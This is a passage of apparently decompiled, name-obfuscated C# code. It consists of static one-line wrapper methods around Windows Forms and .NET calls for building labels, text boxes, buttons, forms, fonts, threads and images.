	static Region _206C_206B_200E_200F_200D_200B_202B_206A_206B_206F_202E_200B_200F_200F_202D_200D_206C_200C_200D_200B_200E_206E_202E_202E_206D_206E_200E_200E_202D_202E_202E_206C_202D_202B_202E_202E_200E_206E_206C_202B_202E(GraphicsPath P_0)
	{
		return new Region(P_0);
	}

	static void _206D_206E_202B_202E_200D_200B_202C_200D_206B_202C_202A_202D_206A_200D_206A_200B_206F_206D_200D_202D_202D_202B_206D_206E_206F_206D_206A_200D_200C_206F_200C_206B_202D_202C_206D_202A_200E_200D_202B_202E(Control P_0, Region P_1)
	{
		P_0.Region = P_1;
	}

	static void _202C_200B_206A_206F_202D_206F_206E_202E_202B_202C_202C_206B_200B_206F_206E_206E_200C_206B_206D_206A_200E_202A_206F_206F_200C_200C_202D_200F_200F_200E_206E_200F_206E_202C_202E_200D_206F_206F_202D_200E_202E(Control P_0, PaintEventHandler P_1)
	{
		P_0.Paint += P_1;
	}

	static void _206D_206E_206F_200E_200F_200B_200B_200E_206F_200B_206B_202C_206D_206B_200D_202D_206E_200F_202C_206A_206D_206E_202B_200B_202A_200B_206C_206A_200E_206D_206A_206C_202C_202C_200B_200D_200D_206C_206C_202B_202E(Control P_0, EventHandler P_1)
	{
		P_0.Resize += P_1;
	}

	static void _206E_206D_206E_200F_200C_200F_200D_202C_206D_206D_200E_206F_200C_206E_200C_202C_206B_206C_200D_200C_206F_206E_202B_200B_200C_200B_206A_202D_202E_206D_202D_202A_206B_200D_202B_206F_200D_206A_202E_206E_202E(Control P_0, AnchorStyles P_1)
	{
		P_0.Anchor = P_1;
	}

	static Control.ControlCollection _200F_206A_206E_202C_202D_202D_206A_202D_202C_206D_206A_206B_200F_206B_200B_200F_202B_200B_206C_202E_206E_200D_200D_206E_202B_206F_200B_200F_200B_202E_206C_206F_206C_200E_206F_202C_200B_206C_202A_200E_202E(Control P_0)
	{
		return P_0.Controls;
	}

	static void _202B_206A_202A_202A_200F_206C_202C_206F_206F_202E_202A_202E_206C_206B_206B_202D_200E_206F_202A_202D_200C_206B_206A_200F_206C_202A_202C_200F_206F_200E_206D_206C_202B_206A_202A_202D_206E_206D_200D_206B_202E(Control.ControlCollection P_0, Control P_1)
	{
		P_0.Add(P_1);
	}

	static Label _200C_202E_202C_206A_200B_206B_206A_200D_202E_200C_206C_202E_200E_206C_206A_202B_202A_200F_202B_206C_202C_200B_200F_206F_200E_206D_202E_206F_202B_206F_202C_206B_206C_206D_206E_202D_206F_202E_202E_202D_202E()
	{
		return new Label();
	}

	static void _206D_202C_206F_200D_202E_200C_202B_206F_206F_206D_206E_200E_200E_202C_206C_206D_206E_206A_202D_206A_202B_200E_202D_202A_200B_206B_206C_200F_202E_202B_202A_202D_206B_206C_202D_200C_200E_200E_202C_200F_202E(Control P_0, string P_1)
	{
		P_0.Text = P_1;
	}

	static void _200D_206D_206D_202B_202A_200F_202D_202E_202C_202B_200F_200D_206E_200E_202C_202C_206F_206A_200D_206B_200D_200B_202B_206D_206D_200D_206E_200B_200D_206A_206D_206E_200E_202D_202C_200E_200F_200B_206C_206E_202E(Control P_0, Font P_1)
	{
		P_0.Font = P_1;
	}

	static void _206C_206A_200E_202C_206F_206E_202B_200E_206E_202E_206B_202B_206D_202E_200E_202D_200B_200B_206C_202D_200D_202D_200C_206B_206D_202B_200C_202A_200F_206F_206A_202D_202B_202A_206F_202D_202A_206A_206D_200D_202E(Control P_0, Color P_1)
	{
		P_0.ForeColor = P_1;
	}

	static void _206B_202B_206E_202B_200D_202D_200B_200F_200B_202A_202B_200B_206E_206D_200B_202D_206E_206E_202E_202A_206C_206E_202A_202B_206B_206B_206C_200F_200B_206B_202D_206C_202D_206A_206D_200F_202E_200C_200F_202C_202E(Control P_0, bool P_1)
	{
		P_0.AutoSize = P_1;
	}

	static Size _206A_206D_200E_202D_202B_206E_202C_200E_206E_202B_206C_206A_206B_200C_206B_202E_202D_200E_200B_200E_206D_206D_206A_200F_202E_200D_206C_206B_206F_206D_206B_200D_206A_206E_206F_202E_200E_200D_206B_200C_202E(string P_0, Font P_1)
	{
		return TextRenderer.MeasureText(P_0, P_1);
	}

	static int _206D_200B_202A_202D_206A_206D_206B_206C_200E_202B_200C_206B_200F_202C_202E_202B_200C_202D_200F_202B_206B_202D_200E_206D_202D_202D_200B_202A_200F_202E_202E_206E_206E_200B_206A_202B_202D_206D_200D_202E(Control P_0)
	{
		return P_0.Width;
	}

	static void _206B_206E_206C_206A_202D_202B_200B_200F_200F_206C_202B_202D_200D_202C_206D_202A_206F_206B_200F_202E_206F_200F_200D_206B_206E_200B_202A_200B_202A_206D_202E_200D_206B_206F_206C_200F_202E_206A_206D_202A_202E(Label P_0, ContentAlignment P_1)
	{
		P_0.TextAlign = P_1;
	}

	static TextBox _200B_200C_206D_202D_206F_206F_202D_206E_200B_200C_200C_200C_200D_202E_206E_206A_202C_200D_202B_206B_206E_202C_200F_200C_200D_206A_202C_200F_206F_202D_202B_202B_206A_206F_202A_200D_200D_202A_200E_200C_202E()
	{
		return new TextBox();
	}

	static void _202D_202B_206B_200B_202C_206D_206D_200E_202D_202E_206A_200D_206B_202E_200E_202C_202E_200C_202E_200E_200C_202B_202D_200E_202A_200B_206F_202E_206B_200C_206A_206D_202C_200D_206D_202C_206A_200B_200D_202B_202E(TextBoxBase P_0, BorderStyle P_1)
	{
		P_0.BorderStyle = P_1;
	}

	static void _206B_200B_202E_202C_202C_206F_206F_206E_202C_202C_200D_202D_206B_200C_200B_202E_200E_200C_206E_206B_206E_200D_200C_200F_202C_202E_202A_200E_200D_202E_202E_206D_206C_206F_202C_200B_200C_202E_200B_202A_202E(TextBoxBase P_0, bool P_1)
	{
		P_0.Multiline = P_1;
	}

	static void _202D_202B_202E_206D_200D_200B_202B_206A_200C_200B_202C_206D_202D_206D_202D_200D_200D_200D_206D_206F_200B_200F_202E_206B_200F_206A_202B_200B_206B_206C_202E_206E_206C_206D_206F_202D_202D_206C_200F_202B_202E(TextBoxBase P_0, bool P_1)
	{
		P_0.WordWrap = P_1;
	}

	static void _200C_206A_200E_200D_206F_206D_202B_202C_206F_206F_202A_206C_206A_200F_200C_202E_206B_206A_206D_200F_206D_202C_206A_206F_202A_202A_200C_202B_202E_206E_206C_200F_200F_206E_206F_200B_200F_202E_206D_206A_202E(TextBox P_0, ScrollBars P_1)
	{
		P_0.ScrollBars = P_1;
	}

	static void _206A_206F_206D_200C_200D_200B_200C_202B_200D_206E_206B_206A_206D_200C_206C_202D_202B_202C_200B_206D_206A_202A_206C_206E_200C_200D_206B_206C_202C_202C_200E_200F_206A_202D_200C_206F_200B_202D_202A_202E(Control P_0)
	{
		P_0.Invalidate();
	}

	static Button _200E_206E_200C_202A_202E_206D_200E_206E_206B_200F_206A_200D_206E_202C_200D_202B_202B_206F_206F_202B_202B_200D_202E_200F_202E_202B_202D_206B_202A_200F_200D_200E_206C_200F_200C_206F_206D_200D_202E_206E_202E()
	{
		return new Button();
	}

	static void _200D_206A_202E_200C_202C_206B_200E_206D_202D_200C_206A_206B_200C_202A_200E_200E_202D_202D_206B_202B_200C_200D_200B_206E_200F_202E_200B_200D_200C_206F_200D_206B_206B_202E_206A_202E_202C_202E_200D_206C_202E(ButtonBase P_0, FlatStyle P_1)
	{
		P_0.FlatStyle = P_1;
	}

	static Cursor _202B_200D_200F_202C_200C_202A_206B_200F_202B_202D_202C_200D_200D_202C_202B_200B_206C_200E_200D_206C_206E_202B_206D_200E_200E_206C_202E_206E_206C_200F_206A_200E_200F_202A_206E_202C_202C_200D_202E_202E()
	{
		return Cursors.Hand;
	}

	static void _200D_202B_200C_206D_202E_200E_202E_200C_206A_202E_206B_202C_206E_202B_202B_206B_200C_200F_202B_200B_206B_206E_202A_202C_200F_202B_200E_206C_206B_206D_202C_200C_200E_206C_202C_200B_200F_206B_200F_206E_202E(Control P_0, Cursor P_1)
	{
		P_0.Cursor = P_1;
	}

	static void _200C_206A_200D_202D_202B_202E_206B_200F_200F_202D_206F_200C_206C_200F_200F_202B_202D_200F_206A_202A_206C_200B_206B_206D_202A_206A_200B_200F_200D_200C_206E_206D_200E_202D_200E_200F_200E_202E_206C_200D_202E(Control P_0, bool P_1)
	{
		P_0.TabStop = P_1;
	}

	static void _206B_202E_200B_206E_200C_206E_200C_206C_200F_206A_202A_202E_206E_206A_200C_206E_202A_200F_202C_206A_206C_200C_202A_200C_206C_206E_200B_206B_200C_202B_202A_200B_206E_200D_206D_206C_202A_206C_202B_202E(ButtonBase P_0, bool P_1)
	{
		P_0.UseVisualStyleBackColor = P_1;
	}

	static void _200E_200B_200D_202A_206D_206B_206A_200E_202D_200B_206D_206C_206D_206E_200B_206D_206F_200D_206A_202D_206C_200F_202C_202E_200D_202C_202E_206B_202D_202A_206F_200C_206B_200B_200E_206A_200E_200C_206F_200F_202E(Control P_0, object P_1)
	{
		P_0.Tag = P_1;
	}

	static Color _200C_200C_200B_200B_202D_206D_202D_200E_202B_206C_202C_202D_206A_202B_200C_202C_202C_202A_200F_202B_200C_206E_202C_202E_202B_202E_206E_200C_206C_200F_200F_200F_206F_206E_206A_202A_200D_206B_202A_202C_202E(Color P_0, float P_1)
	{
		return ControlPaint.Light(P_0, P_1);
	}

	static Color _206C_200E_206C_206E_200F_202B_200C_200C_202B_200F_206C_200C_202E_206D_202C_200E_202D_206A_202A_202A_206D_202C_206D_206E_206D_202A_206E_206F_200B_206D_202B_206B_200E_200B_202A_200F_202A_200B_206E_202B_202E(Color P_0, float P_1)
	{
		return ControlPaint.Dark(P_0, P_1);
	}

	static FlatButtonAppearance _206E_200F_202B_200D_206C_202C_202E_202A_206A_200B_200F_206B_200D_202C_200B_206F_206B_200C_202B_206A_202A_206F_200F_206E_202B_202C_200C_200F_206C_202B_200B_206F_200C_200D_200F_200F_202B_200B_200E_200C_202E(ButtonBase P_0)
	{
		return P_0.FlatAppearance;
	}

	static void _206D_206A_202E_202A_202D_206F_206C_206E_200B_206E_200E_202C_200F_202A_200C_202B_206D_202D_200B_206A_206F_206E_202E_200F_206E_206E_206C_200C_206B_202B_200D_206B_202E_200F_200D_202D_202C_206C_206B_200F_202E(FlatButtonAppearance P_0, int P_1)
	{
		P_0.BorderSize = P_1;
	}

	static void _200C_206D_202D_202C_202E_206F_202B_202D_200B_202A_200D_202C_206C_200C_206C_200D_202C_202A_200B_206C_206D_202A_206B_206D_200F_206D_200B_202A_206E_202D_206E_202C_202A_202A_200E_206A_206C_206E_206D_206E_202E(FlatButtonAppearance P_0, Color P_1)
	{
		P_0.MouseOverBackColor = P_1;
	}

	static void _206C_206A_200D_200F_206B_206B_206B_202C_206F_202A_200B_206B_202E_206D_200F_200F_202E_200D_202A_202C_202D_206D_200C_202B_200F_206A_200B_202B_200E_202D_206E_200E_206F_200B_200F_202E_200D_206D_202E_200C_202E(FlatButtonAppearance P_0, Color P_1)
	{
		P_0.MouseDownBackColor = P_1;
	}

	static void _206B_202E_202E_202B_202C_206E_200D_200F_200D_202C_200F_200E_206A_202E_206D_200D_206B_202C_202B_202B_200C_206C_200E_202D_202E_206C_206A_202E_200D_202B_200F_202C_206B_206F_206B_200B_200E_200D_202A_206A_202E(Control P_0, bool P_1)
	{
		P_0.Enabled = P_1;
	}

	static object _202D_206C_206A_206E_202D_202C_200F_206A_202D_202B_206A_206A_200C_200D_200C_202E_200B_200C_200B_200F_202B_206E_202A_206C_206C_206B_206A_202C_202D_206E_206E_202E_200C_202E_200F_200B_202A_206A_202E_200D_202E(Control P_0)
	{
		return P_0.Tag;
	}

	static Thread _200E_202B_200B_202B_200C_206F_206B_202A_200E_202D_206D_206E_202C_202E_206F_202E_206E_200E_202D_206C_200C_206B_200B_202C_202C_200B_200B_200E_206B_206F_206B_206A_200B_200B_202E_202C_206E_202E_200F_206B_202E(ThreadStart P_0)
	{
		return new Thread(P_0);
	}

	static void _206E_206E_202D_200B_200B_206C_206D_202B_200B_206F_200E_202A_202A_200F_200E_202C_202A_200C_206A_202B_206B_200D_206B_202A_202B_200F_202E_206B_206B_206F_202C_202B_202A_206B_202E_200B_206B_206C_202E_206D_202E(Thread P_0, bool P_1)
	{
		P_0.IsBackground = P_1;
	}

	static void _206D_202C_206F_202A_206D_200B_200C_200E_202B_206B_206E_206E_200E_200B_206F_206D_206F_206C_206F_206A_200F_200B_200E_206B_206A_202D_206C_200C_200B_200B_206D_206F_200B_202C_206D_200C_200E_200B_206A_202A_202E(Thread P_0, ApartmentState P_1)
	{
		P_0.SetApartmentState(P_1);
	}

	static void _202D_206F_202A_200E_206E_202A_202A_200E_200D_206D_200F_200E_202C_200E_202A_200F_202E_206B_200C_206D_202C_202D_200F_202A_200C_206E_202B_206D_206A_206D_202C_202D_202B_206C_206B_202B_202B_202B_202E_202E(Thread P_0)
	{
		P_0.Start();
	}

	static bool _202C_202D_206A_202D_202C_202E_206E_202B_206A_200B_202A_206F_200D_200C_200D_202C_206D_206E_206C_202B_206D_200B_200F_202C_200D_200D_202D_202C_206D_206D_200B_200B_200B_206D_202A_202C_202A_200B_200C_200E_202E(Thread P_0, int P_1)
	{
		return P_0.Join(P_1);
	}

	static Font _206F_206E_202E_206F_202E_202E_206A_202E_202C_200C_206B_200C_202B_202D_202A_206A_202E_200C_202D_202D_206E_202E_206E_206B_202A_206F_200D_202A_202C_202D_202C_202B_202A_206E_206E_200C_202D_200D_200C_202C_202E(string P_0, float P_1, FontStyle P_2)
	{
		return new Font(P_0, P_1, P_2);
	}

	static Font _200C_206D_200D_206C_206F_206E_200F_200C_206D_206C_202B_200B_200F_200E_206E_206B_202C_200B_200B_206F_200F_206B_202B_202A_206C_206A_206D_202B_202A_200E_200F_200C_200B_206D_200F_206D_200C_202A_202D_200C_202E(string P_0, float P_1)
	{
		return new Font(P_0, P_1);
	}

	static void _200D_206A_206B_206F_202C_206C_206F_200D_200E_206B_200D_202E_200F_206C_206B_202E_200D_200C_202D_206B_200F_200E_202D_206B_200D_200D_202D_202C_206B_206B_206D_206D_200B_202E_206C_202D_206D_202A_202D_206F_202E(Form P_0, FormBorderStyle P_1)
	{
		P_0.FormBorderStyle = P_1;
	}

	static bool _206F_202E_206F_200B_202B_200D_206B_200F_206A_206C_202A_200C_206C_206A_200D_202D_202E_200B_206D_200C_200E_200D_200B_200C_206C_206E_200B_206C_202C_206E_200C_202D_200C_200D_206E_202D_200E_206C_202E_206B_202E(Control P_0)
	{
		return P_0.Visible;
	}

	static void _206D_202C_206D_206B_202E_206A_206F_206F_200F_206A_200B_200E_206D_202D_206E_202D_200B_202C_206A_206E_200D_202E_206D_206F_202B_202E_200F_200C_202B_200F_202E_206D_206F_200E_202B_200D_200B_200F_200B_202C_202E(Form P_0, FormStartPosition P_1)
	{
		P_0.StartPosition = P_1;
	}

	static void _202C_202A_202E_202C_206C_206B_206D_202A_200B_200D_206F_202B_200B_200E_200E_206B_206D_206E_206C_206E_202C_206D_202C_206E_206A_200B_202C_206C_206A_202B_200B_206F_206E_206F_202B_206A_206C_206A_200F_202D_202E(Form P_0, bool P_1)
	{
		P_0.ShowInTaskbar = P_1;
	}

	static void _200F_206E_202E_200C_206E_206C_206F_206E_202D_206E_206A_206C_206F_202A_200E_200E_206E_200B_200D_200C_202C_200D_206A_206E_200D_206C_202A_200B_202A_206D_200C_202D_206D_202A_206A_206D_202B_206E_200B_200D_202E(Control P_0, int P_1)
	{
		P_0.Width = P_1;
	}

	static void _200C_206C_200B_206D_206A_206F_200E_202D_206B_206C_202D_202E_200C_202A_200B_206B_200D_206C_202C_206B_202C_200D_200F_202A_206C_202D_200E_206A_200B_200B_200D_202B_200C_202A_202D_200C_200E_202E_202A_206F_202E(Form P_0, bool P_1)
	{
		P_0.KeyPreview = P_1;
	}

	static string[] _206C_206B_206D_206D_206A_206E_202A_200B_206B_202C_200F_202C_202D_200B_202C_202A_206B_200D_200C_202D_202D_206E_202E_200E_200F_206B_206C_206E_200B_200E_206B_200F_200E_206F_200E_200F_206D_202C_200B_200D_202E(string P_0, char[] P_1)
	{
		return P_0.Split(P_1);
	}

	static int _200C_202A_206B_200D_206F_206D_202E_206D_200D_206B_202C_206B_202B_206B_206B_202A_200B_206E_202C_206A_206B_206A_206B_206B_202C_206A_202A_202A_206F_206D_206B_206F_200B_202D_202C_206D_206F_200F_206A_200F_202E(string P_0)
	{
		return P_0.Length;
	}

	static Size _206D_206C_206D_206A_200B_206D_202A_200C_206A_200D_202A_206A_206F_202A_200B_202D_200D_206D_202D_206D_202A_200D_200E_200E_200B_200C_206B_200D_200C_200E_200C_202C_202B_206E_206C_202B_206D_206E_202B_200E_202E(string P_0, Font P_1, Size P_2, TextFormatFlags P_3)
	{
		return TextRenderer.MeasureText(P_0, P_1, P_2, P_3);
	}

	static int _202B_206B_202D_202D_206E_200F_206F_206F_206B_202B_206C_202D_200D_200C_202E_200D_200F_202B_206C_200C_206A_202A_202B_202B_202D_200F_200E_202A_206E_206D_202A_200D_200F_206E_206D_206E_202D_206E_206A_206F_202E(string P_0, string P_1)
	{
		return P_0.IndexOf(P_1);
	}

	static FontFamily _200E_202C_200E_200E_202A_206A_206D_202B_202D_202B_206D_202B_206F_206E_202E_200E_200E_200E_200E_206D_206D_202B_200F_202B_202E_200C_206A_206C_206D_202C_202B_200B_206E_206D_200D_200F_202C_206B_206F_202D_202E(Font P_0)
	{
		return P_0.FontFamily;
	}

	static Font _200E_202D_206E_202D_200C_202C_202E_206A_202E_202D_206A_202B_200D_202A_200B_200E_202E_206C_200D_206A_206F_206E_206A_200D_206F_200E_202B_200E_202D_200D_202E_200B_200B_206A_202B_206E_206A_200B_202B_202A_202E(FontFamily P_0, float P_1, FontStyle P_2)
	{
		return new Font(P_0, P_1, P_2);
	}

	static int _206F_206B_202D_206C_200F_202B_206F_202A_200F_202E_202E_200D_200C_200C_200C_206C_202E_202C_200C_200E_206B_206C_202A_202A_202C_206A_200D_206B_202D_200C_200F_200C_202B_206B_206E_202B_202C_200E_200E_200D_202E(int P_0, int P_1)
	{
		return Math.Max(P_0, P_1);
	}

	static void _200E_206C_206B_206F_200B_202A_206A_200D_206A_206A_202E_206F_206F_200F_202C_206B_200C_206C_202B_202B_200E_206E_202C_206C_202C_202C_200B_202B_202E_200E_206F_202D_202A_206D_200C_206D_200E_200C_200D_206F_202E(Button P_0, DialogResult P_1)
	{
		P_0.DialogResult = P_1;
	}

	static void _206C_202B_200B_200C_200F_202E_202B_206A_202E_202E_206F_202B_202C_202D_206D_202B_202D_200E_206B_200E_200B_202E_206F_202B_206B_200B_206E_206D_206F_202C_206F_200E_206E_206B_206F_200D_200B_206F_200E_206C_202E(Control P_0, int P_1)
	{
		P_0.Height = P_1;
	}

	static int _206C_200B_202B_200D_206E_202E_202C_200C_200E_206E_200F_200B_206C_202B_206C_206C_202C_206D_206D_206B_200F_206B_200B_202E_200C_206A_200B_202B_200B_206E_200D_200D_206D_202E_202D_202D_206E_200F_200C_202A_202E(Control P_0)
	{
		return P_0.Height;
	}

	static void _200B_200F_200E_206B_206A_206F_206D_200C_202D_200B_200D_200B_200F_200C_200E_202C_200D_206A_206A_202E_200E_200D_200F_202A_206B_202D_202B_202C_206D_202D_206A_200E_200F_206D_206E_202D_200D_206B_202D_200F_202E(Control P_0, KeyEventHandler P_1)
	{
		P_0.KeyDown += P_1;
	}

	static void _206A_202E_200D_202C_200D_200F_200B_206D_206D_202D_202C_200B_206D_202B_206C_206C_200E_202E_202E_206D_206E_202D_202C_200E_200D_206D_202D_200E_202C_206F_202D_202C_200E_202C_206B_206D_202B_202C_200C_202C_202E(Control P_0, MouseEventHandler P_1)
	{
		P_0.MouseDown += P_1;
	}

	static void _206C_200D_206A_202B_202C_206A_202C_200B_202D_202D_202C_206F_200E_206B_202C_206D_202D_206B_202B_200D_202B_200E_206D_202A_206F_202D_206B_202E_200C_202E_206C_202D_200C_206E_202A_206E_206F_206C_206F_202C_202E(Control P_0, MouseEventHandler P_1)
	{
		P_0.MouseMove += P_1;
	}

	static void _202D_202D_206E_202B_206E_200F_202E_206E_206E_206D_206A_202E_202B_206D_202E_206C_202B_206C_200E_206A_206B_206C_202C_202D_202B_200F_206D_206D_200B_200E_206B_200F_206F_200C_206A_206F_206D_206D_202A_206A_202E(Control P_0, MouseEventHandler P_1)
	{
		P_0.MouseUp += P_1;
	}

	static DialogResult _200D_206F_202A_200C_206A_200B_206A_202A_206D_206F_202A_202C_206F_200E_202B_206E_200D_202E_200D_200F_206B_200F_200B_206C_200B_202A_202E_202C_202C_200C_202B_206E_202E_202E_206F_206E_200B_200B_206B_206C_202E(Form P_0, IWin32Window P_1)
	{
		return P_0.ShowDialog(P_1);
	}

	static Form _202D_202A_206E_206D_200F_206E_200B_200C_206A_202B_206B_202A_202D_202D_206B_206A_200F_200C_202C_206F_200D_202B_202E_206B_206D_200C_200C_200C_206D_202A_206A_206B_200C_200B_206B_200F_206B_200C_200E_202B_202E()
	{
		return new Form();
	}

	static void _200C_200C_200B_202C_202E_202A_206D_206D_202A_202E_200C_200D_200F_206C_206A_202C_206E_200B_200E_200B_206E_200D_206B_200B_206C_200C_202A_206A_200F_202B_202A_202D_202B_200F_200D_202C_200C_206E_200B_206C_202E(Control P_0, EventHandler P_1)
	{
		P_0.Click += P_1;
	}

	static void _200E_202B_202A_202C_202D_202A_202C_200D_202B_202C_206C_200D_200C_202B_202C_202E_200E_206A_202B_206F_200E_202D_206F_206E_202D_200B_206C_206E_202A_202D_206F_200B_200D_200E_206C_202E_202C_200E_202D_206A_202E(TextBox P_0, CharacterCasing P_1)
	{
		P_0.CharacterCasing = P_1;
	}

	static void _202B_202C_202C_206C_200D_200F_200C_206F_206F_200F_202C_202D_202D_206F_202A_202B_200F_206A_206D_200F_206A_202B_202A_202B_202A_202C_202E_206C_200C_206C_200D_202E_200E_200C_206E_206B_206B_202D_206A_200E_202E(Control P_0, EventHandler P_1)
	{
		P_0.GotFocus += P_1;
	}

	static void _202A_200F_202B_200F_202E_206D_202B_206E_202B_206E_200F_202C_206F_202E_200C_206D_200E_200C_202B_206F_202C_206A_200C_206E_200D_206C_206B_202B_206C_206A_200F_200D_202E_202C_200C_200F_206F_206B_206F_206F_202E(Control P_0, EventHandler P_1)
	{
		P_0.LostFocus += P_1;
	}

	static void _200B_200D_202D_206D_206A_202D_206F_200E_200D_206E_202A_200C_206B_200C_200D_202A_206B_206B_202D_200B_206A_202C_200E_202B_202B_206A_200C_200F_202E_206B_206D_200B_202D_206E_206B_206C_202B_202A_206F_202B_202E(Control P_0, bool P_1)
	{
		P_0.Visible = P_1;
	}

	static void _202B_200C_202E_206C_200F_202A_206C_202C_200C_200C_200B_202E_200C_200E_200F_206B_206C_206C_202E_200C_200D_206C_206F_202C_202A_202C_200D_200E_200F_202B_206F_200C_200D_200E_206F_202A_206C_200F_200E_206F_202E(Control P_0, EventHandler P_1)
	{
		P_0.TextChanged += P_1;
	}

	static string _202A_200F_200B_206D_202C_202A_200B_206F_200B_206A_200E_202C_200D_206C_206E_202D_200C_202A_206D_200F_200B_202C_200D_202C_202B_200F_206A_200E_206B_200D_206E_206D_202A_202C_200B_200B_206F_202C_200F_206B_202E(Control P_0)
	{
		return P_0.Text;
	}

	static void _200F_206D_206E_202A_206C_206C_206A_202C_206C_206D_200D_200F_202B_202C_206B_202D_202B_200C_206C_202E_202D_206E_206F_206F_206F_200C_206E_200B_200F_200E_206B_206F_200B_202D_206B_200C_200C_206F_206C_202B_202E(Form P_0, EventHandler P_1)
	{
		P_0.Shown += P_1;
	}

	static void _200B_202B_200B_202B_202D_202B_206E_200F_206D_200D_202B_202A_206C_202D_206A_202B_206D_202E_200E_200F_206E_200D_202E_202A_202D_202D_206B_200E_206B_206B_200D_202D_202B_200E_206F_200C_206C_206B_202B_202D_202E(ContainerControl P_0, Control P_1)
	{
		P_0.ActiveControl = P_1;
	}

	static void _202C_200E_200D_206D_200E_206A_200B_200D_202C_202A_200B_200C_202C_202E_202B_206B_206A_200E_200B_202B_200D_206D_202E_200B_202C_202A_200E_206F_202D_206D_200D_202B_206C_206F_200C_200D_206C_206A_200E_202C_202E(TextBoxBase P_0, int P_1)
	{
		P_0.MaxLength = P_1;
	}

	static void _206F_206A_202C_200B_200E_200D_206C_200F_206C_202D_200C_202A_202D_200B_202B_202D_202E_206D_206A_200C_202C_206A_206E_206C_200B_202E_206E_202B_206A_206E_206E_200E_202A_202C_200D_200F_202D_206A_206F_200D_202E(Form P_0, IButtonControl P_1)
	{
		P_0.AcceptButton = P_1;
	}

	static void _206C_202C_202B_206E_206F_206C_206B_206A_206E_202C_200D_202A_200E_206B_202E_200E_206A_202C_206A_206D_202E_206B_202D_200B_202D_202B_200C_200B_200F_202A_202B_206D_200E_206B_200E_200E_206F_206B_202A_206F_202E(Form P_0, IButtonControl P_1)
	{
		P_0.CancelButton = P_1;
	}

	static void _200F_202D_206C_200E_206A_202A_206C_206C_202E_200C_200D_206A_206F_200F_206D_202A_202C_206C_200E_202C_206B_206E_206E_206A_206F_202C_202C_202B_202B_202D_206E_202B_200C_200C_202D_206F_200E_206C_200B_206E_202E(Label P_0, bool P_1)
	{
		P_0.AutoEllipsis = P_1;
	}

	static PictureBox _206C_200B_206A_206D_206C_200F_206A_202B_206B_206D_202B_202D_200B_206E_202D_200C_200B_200B_200F_202D_200B_202E_200F_206B_200B_206D_206D_202B_206E_202C_206F_202A_206C_206F_200B_202E_206C_202D_200F_200E_202E()
	{
		return new PictureBox();
	}

	static void _206C_202E_206D_206B_206B_200C_200E_202D_206F_206D_206C_206D_200D_200E_206F_206A_200D_200F_200F_206D_202C_200E_200C_206B_200C_200C_206D_202D_202A_206D_202A_200F_206E_200C_202C_206B_200C_200F_206F_206C_202E(PictureBox P_0, PictureBoxSizeMode P_1)
	{
		P_0.SizeMode = P_1;
	}

	static double _200F_202C_206C_200F_206A_202C_202C_206B_206D_200C_202A_206F_200D_200C_206F_202B_206A_206C_200D_206E_202C_206C_206A_206B_202B_202E_202E_206D_200C_206E_202E_200C_202B_200C_202D_206A_200C_200D_202E_206D_202E(double P_0)
	{
		return Math.Round(P_0);
	}

	static string _202E_202C_200F_202B_202E_206A_202B_206F_206D_206B_200F_206F_206D_206E_202A_202C_206C_200D_200F_206B_200D_200B_206E_206D_202A_202B_202A_206D_200F_202D_202C_206B_206F_200C_206A_202A_200B_200B_200B_202C_202E(object P_0, object P_1, object P_2)
	{
		return string.Concat(P_0, P_1, P_2);
	}

	static MemoryStream _200E_206F_206D_206B_206F_202C_206B_200D_202D_200F_206D_202E_200B_202A_206D_200B_200C_206D_202C_206E_206A_202E_206D_206B_202C_202B_206E_200B_202E_202A_202B_200D_202D_206A_206C_200B_206B_202A_206A_200C_202E(byte[] P_0)
	{
		return new MemoryStream(P_0);
	}

	static Image _206D_200F_200E_202C_202E_200E_206A_200D_202C_202C_206B_200D_206A_206D_200B_206D_200D_200F_200C_200C_202B_202D_202D_206C_206E_202B_202E_202E_200C_200F_206F_200E_200D_206C_206B_202B_202C_202E_202D_202E_202E(Stream P_0)
	{
		return Image.FromStream(P_0);
	}

	static void _202B_202B_200C_200C_202D_200B_200C_202A_202D_202C_206C_206F_206E_206F_202E_200C_200E_206C_202B_206C_202E_200D_200C_200B_202C_200D_200B_200B_202C_206E_200E_206E_202C_206F_202B_202B_200C_200C_200E_200E_202E(PictureBox P_0, Image P_1)
	{
		P_0.Image = P_1;
	}

	static void _200B_202C_202A_200D_206F_202B_202B_200D_202E_206A_202A_202C_206F_206E_206E_206A_206D_202B_206E_202D_206B_206C_206E_202C_202B_200D_206C_202A_200C_206E_206C_200B_202C_206C_202A_202A_200B_206C_206D_206E_202E(IDisposable P_0)
	{
		P_0.Dispose();
	}

	static string _206D_206A_202E_202D_202B_200E_200E_202B_200C_202D_202A_206B_202B_206A_200C_200F_200D_202A_202E_202C_200B_202A_202C_202E_202B_202A_206F_202A_206B_202D_202D_200B_200D_206E_202B_200C_202D_206B_200D_202E(object[] P_0)
	{
		return string.Concat(P_0);
	}

	static string _206E_206D_202D_202D_206C_202A_206E_202C_202B_206C_206A_206E_202B_202B_200B_206D_206A_202A_202D_200E_202A_202B_202E_206C_206F_202B_206F_202E_206F_200D_200C_200E_200B_206C_200B_206C_206A_200D_206B_206B_202E(object P_0, object P_1)
	{
		return string.Concat(P_0, P_1);
	}

	static void _200B_200E_206C_200D_202A_206F_200C_202E_200B_206E_202B_200C_206A_206A_200B_202C_200F_202B_206C_206C_206E_206C_202A_202D_206E_200E_200E_202C_206E_200C_200B_206A_206E_200D_202D_200D_202D_200F_206F_206B_202E(int P_0)
	{
		Thread.Sleep(P_0);
	}

	static CheckedListBox _202E_202E_202D_200E_206C_206F_202C_200E_202B_202D_206E_206F_202B_200D_200B_200F_206A_200F_200E_202A_202A_202B_206B_206B_200C_202C_202B_206D_200F_206D_200C_200C_200F_200D_200F_200F_200B_202D_202D_206B_202E()
	{
		return new CheckedListBox();
	}

	static void _200B_202C_202C_202E_202C_202A_200E_200F_202A_206C_206C_200B_206F_206E_206F_206B_202D_206D_206C_206A_200E_206D_206D_202B_200F_202C_200C_206E_202D_206C_206A_200C_200B_200C_206C_200B_200F_206C_200F_206E_202E(ListBox P_0, BorderStyle P_1)
	{
		P_0.BorderStyle = P_1;
	}

	static void _206C_200D_202A_206A_200E_200F_206A_202A_202D_206B_202E_200E_202A_202E_202C_206D_202E_206A_200D_202C_206C_202E_200C_202D_202D_200C_206F_202E_202D_206F_202D_202A_206B_206F_206A_206C_206D_206B_206F_202E(CheckedListBox P_0, bool P_1)
	{
		P_0.CheckOnClick = P_1;
	}

